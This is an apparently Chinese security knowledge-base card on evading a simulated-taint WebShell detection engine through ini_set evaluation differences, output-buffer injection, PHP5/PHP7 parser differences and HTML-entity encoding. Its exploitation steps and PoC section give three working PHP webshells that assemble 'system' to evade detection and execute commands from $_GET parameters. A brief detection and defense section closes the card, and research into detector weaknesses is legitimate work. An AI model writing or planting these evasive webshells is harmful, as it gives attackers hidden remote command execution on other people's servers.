---
id: web-php-rce-webshell-simulated-taint-eval-differential
title: PHP WebShell 绕过模拟污点引擎：解析器版本/多字节编码/ini_set 求值差异让引擎算出安全常量
type: scenario
domain: web
path: web/php/rce
technique: simulated-taint-engine-eval-differential
tags:
- php
- webshell
- evasion
- taint-analysis
- simulated-execution
- ini-set
- output-buffer
- parser-differential
- multibyte
- php5
- php7
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:33:17+08:00'
  notes: 已对照原文核对：bcmath.scale/bcadd 小数位、zend.enable_gc/gc_enabled、arg_separator.output+http_build_query、precision+ob_start 取 print_r 浮点、pcre.backtrack_limit 令 matches 为空、error_append_string 报错缓冲 substr(138,6)、PDOStatement::debugDumpParams 缓冲 substr(48,6)、PHP5/7 $$foo[0] 解析差异、zend.multibyte+declare HTML-ENTITIES 均与原文示例逐项一致；与 environment-differential 卡（外部输入取值差异）机制不同，独立成立。FPM SSRF 为原文方向性建议未实证，卡内已注明；未复现伏魔引擎。
url: /docs/web/php/rce/web-php-rce-webshell-simulated-taint-eval-differential/
draft: false
kb_aliases:
- 伏魔 WebShell 检测绕过
- 模拟污点引擎绕过
- ini_set 免杀 WebShell
- error_append_string 注入 system
- pcre.backtrack_limit 欺骗模拟执行
- declare encoding HTML-ENTITIES 免杀
- $$foo[0] PHP5 PHP7 解析差异
- PDOStatement debugDumpParams 输出缓冲
---

## 一句话结论

以阿里云"伏魔"为代表的 WebShell 检测用模拟污点引擎按自身内置函数模型与默认 ini 值解释执行 AST；若用 `ini_set` 改变内置函数/缓冲区行为（`bcmath.scale`、`zend.enable_gc`、`precision`、`arg_separator.output`、`pcre.backtrack_limit`、`error_append_string`），或利用解析器版本/多字节编码差异（PHP5 `$$foo[0]` 语义、`declare(encoding='HTML-ENTITIES')`），让引擎求出的变量值是安全常量而真实 PHP 执行时拼出 `system`/`session_id` 再作变量函数调用，样本即被判白、真实请求仍执行任意命令。

## 原理

- 模拟污点引擎为避免动态沙箱的环境依赖，用类似 Zend 的虚拟机直接解释 AST，并对"可精确求值"的内置函数按默认行为建模、对输出缓冲区内容做精确模拟。它的判定依赖模型里的求值结果；凡是模型未覆盖的 ini 影响、未建模的内置方法、与真实解析器不一致的语法，都会让"检测时算出的值"与"运行时算出的值"分叉。
- **ini 影响内置函数求值（建模缺口）**：
  - `ini_set('bcmath.scale', 4)` 改变 `bcadd()` 返回的小数位（'3.6900' vs 模型默认的 '3.69'）；用 `explode('.', $result)[1]` 取小数部分，`chr($decimalPart - 常数)` 逐字符拼出 `system` 与 `session_id`。
  - `ini_set($_GET['a'], 0)` 动态把 `zend.enable_gc` 置 0，影响 `gc_enabled()` 返回值；`var_export(gc_enabled(), true)[0]` 取首字符作可变变量名，再 `"system".$b` 拼接后 `$x($$a)` 调用。
  - `ini_set($_GET['x'], "st")` 设置 `arg_separator.output`，`http_build_query(['name'=>'sy','em'=>0])` 得到 `name=syst` + `em=0`，`substr($a, 5, 6)` 恰为 `system`；引擎未模拟"哪个配置项被动态设置为 st"。
  - `ini_set($_GET['x'], 5)` 设置 `precision`，影响 `print_r` 浮点输出，配合 `ob_start(null, 8)` 分段取回缓冲区，用小数位经 `chr()` 拼函数名。
  - `ini_set("pcre.backtrack_limit", 10)` 使 `preg_match` 真实执行时回溯超限返回 false、`$matches` 保持预置值，而引擎按正常匹配结果求值，于是 `$matches[1]/[2]` 在两个世界里不同，再用 `$x."y".$x."s"...` 拼出 `system`。
- **输出缓冲区注入（未建模的缓冲写）**：
  - `ini_set('error_append_string', 'system')` 后故意触发 `$undefined_variable` 报错，错误消息末尾带 `system`；`ob_get_clean()` 取出后用 `substr($output, 138, 6)` 截出 `system` 当函数名调用。
  - `PDOStatement::debugDumpParams()` 把含 `system` 字面量的 SQL 语句打印进输出缓冲区，`ob_get_contents()` 后 `substr($buffer, 48, 6)` 取出调用；引擎未建模该方法对缓冲区的影响。
- **解析器/编码层差异**：
  - PHP-Parser 对变量表达式只按 PHP7 规则解析：PHP7 中 `$$foo[0]` 等价 `${$foo}[0]`，PHP5 中先取 `$foo[0]` 再解引用 `${$foo[0]}`。样例 `$a = end(current(call_user_func($$foo2[0]))); call_user_func($$foo[0], $a);` 在真实 PHP5 下取到 `system` 并执行，而只按 PHP7 求值的引擎得到安全常量。
  - `zend.multibyte`（`INI_PERDIR`，需 `.user.ini`/`.htaccess` 开启）下 `declare(encoding='HTML-ENTITIES');` 会让真实 PHP 词法分析器把后面的 HTML 实体编码（`&#60;&#63;...`）解码为 `<?php system($_GET['a']);?>` 再解析执行；检测器按普通文本看只是一串无害实体编码。
- **为什么成立**：检测引擎追求"精确求值"，就必须自带一份内置函数与 ini 行为的模型；模型不可能覆盖所有 ini（bcmath/gc/precision/pcre）与所有扩展方法（PDO debugDumpParams、soap），也难与目标 PHP 版本的真实语义完全一致（PHP5/7、multibyte）。攻击者只要找到一个"引擎算安全、真机算恶意"的表达即可，检测结果与实际执行解耦。

## 触发条件

- 目标使用基于模拟执行/污点求值的 WebShell 检测（文件中转扫描、云 WAF 文件检测、挑战赛评审）。
- 真实 PHP 版本/扩展与检测器假设不一致（PHP5 目标 + PHP7 解析器；或启用了 bcmath、PDO、soap 等扩展）。
- 所需 `ini_set` 项未被禁用（`disable_functions` 只影响函数，ini_set 本身可用）。
- 攻击者可控制请求参数以触发求值差异（`$_GET` 指定 ini 项名、注入报错等）。

## 利用步骤

1. 确认检测形态：提交含 `ini_set('precision', ...)` 或报错输出的无害探针，观察扫描结果是否随配置/环境变化。
2. 按目标环境选缺口：有 bcmath 用 `bcmath.scale`；有 PDO 用 `debugDumpParams`；PHP5 真机用 `$$foo[0]` 解析差异；可写 `.user.ini` 用 `zend.multibyte` + HTML 实体；通用可用 `error_append_string`/`arg_separator.output`。
3. 编写样本：先让引擎看到一个确定的"安全字符串"，再在真实执行路径上把它变成 `system`/`session_id` 等函数名并调用。
4. 提交扫描确认"白/安全"，再发真实请求携带触发参数（如 `?a=zend.enable_gc&x=arg_separator.output`），验证命令执行回显。
5. 每次请求都要带触发参数；若样本需要写入 `.user.ini`，确认 PERDIR 配置在下一次请求生效。

## PoC

```php
<?php
// 样例一：bcmath.scale 改变 bcadd 小数位，chr() 拼出 system/session_id
ini_set('bcmath.scale', 4);
session_start();
$r1 = explode('.', bcadd('1.234', '2.456'))[1]; // 6900
$r2 = explode('.', bcadd('1.234', '2.012'))[1]; // 2460
$x = chr($r1 - 6785).chr($r2 - 2339).chr($r1 - 6785).chr($r1 - 6784).chr($r1 - 6799).chr($r1 - 6791);
$y = chr($r1 - 6785).chr($r2 - 2359).str_repeat(chr($r1 - 6785), 2)."ion_id";
$x($y());
```

```php
<?php
// 样例二：error_append_string 把 system 写进错误消息，再从输出缓冲截取调用
ob_start();
ini_set('display_errors', '1');
ini_set('error_reporting', E_ALL);
ini_set('error_append_string', 'system');
echo "xxxx";
echo $undefined_variable; // 报错，缓冲区含 system
$output = ob_get_clean();
substr($output, 138, 6)($_GET['x']);
```

```php
<?php
// 样例三：zend.multibyte + HTML 实体编码（需 .user.ini: zend.multibyte=1）
declare(encoding='HTML-ENTITIES');
?>
&#60;&#63;&#112;&#104;&#112;&#10;&#115;&#121;&#115;&#116;&#101;&#109;&#40;&#36;&#95;&#71;&#69;&#84;&#91;&#39;&#97;&#39;&#93;&#41;&#59;&#63;&#62;
```

其余机制（`gc_enabled()` 动态 ini、`arg_separator.output` 拼 `http_build_query`、`precision`+`ob_start` 取 `print_r` 浮点、`pcre.backtrack_limit` 欺骗 `preg_match`、`debugDumpParams` 缓冲注入、PHP5 `$$foo[0]`）按同一思路替换取值/取串环节即可。

## 变体与关联

- 求值差异的通用思路（检测环境与真实环境取值不同）见 [[web-php-rce-webshell-environment-differential-evasion]]；本卡与其差异：该卡从 `$_SERVER`/`QUERY_STRING`/`$GLOBALS`/函数表等**外部输入**取恶意值，本卡是让模拟引擎**内置模型求值出错**（ini/缓冲区/解析器），不依赖外部注入点。
- `pcre.backtrack_limit` 也常被用于让业务正则黑名单失效（[[web-php-rce-pcre-backtrack-limit-false-filter-bypass]]、[[web-php-rce-htaccess-pcre-backtrack-limit-bypass]]），本卡是同一 knob 在"欺骗模拟求值"上的用法。
- 网络函数建模不全的思路：检测器只把 `curl` 当 sink 时，可用 `socket_*` 仅作 SSRF 跳板、把真正的命令执行放在外部（如 FPM 9000 上），文中仅提出方向、未给完整链，可信度有限。
- 局限：各类差异依赖真实 PHP 版本与扩展；PHP7+ 的 `preg_match` 失败时 `$matches` 行为、PHP8 语法变化都可能使样本失效，需按目标重测。

## 检测与防御

- 检测：文件中出现 `ini_set` 修改 `precision`/`pcre.backtrack_limit`/`error_append_string`/`arg_separator.output`/`bcmath.scale`/`zend.*`；`declare(encoding=...)`、`zend.multibyte` 写入 `.user.ini`/`.htaccess`；输出缓冲（`ob_start`/`ob_get_*`）后接 `substr(...)(...)` 动态调用。
- 防御：检测器对 ini_set 涉及的配置项建模或直接标记；解析目标真实 PHP 版本语法；对 multibyte 编码文件先按声明编码解码再扫描；运行时 RASP/EDR 监控动态函数调用与子进程（模拟引擎只能覆盖静态层）。
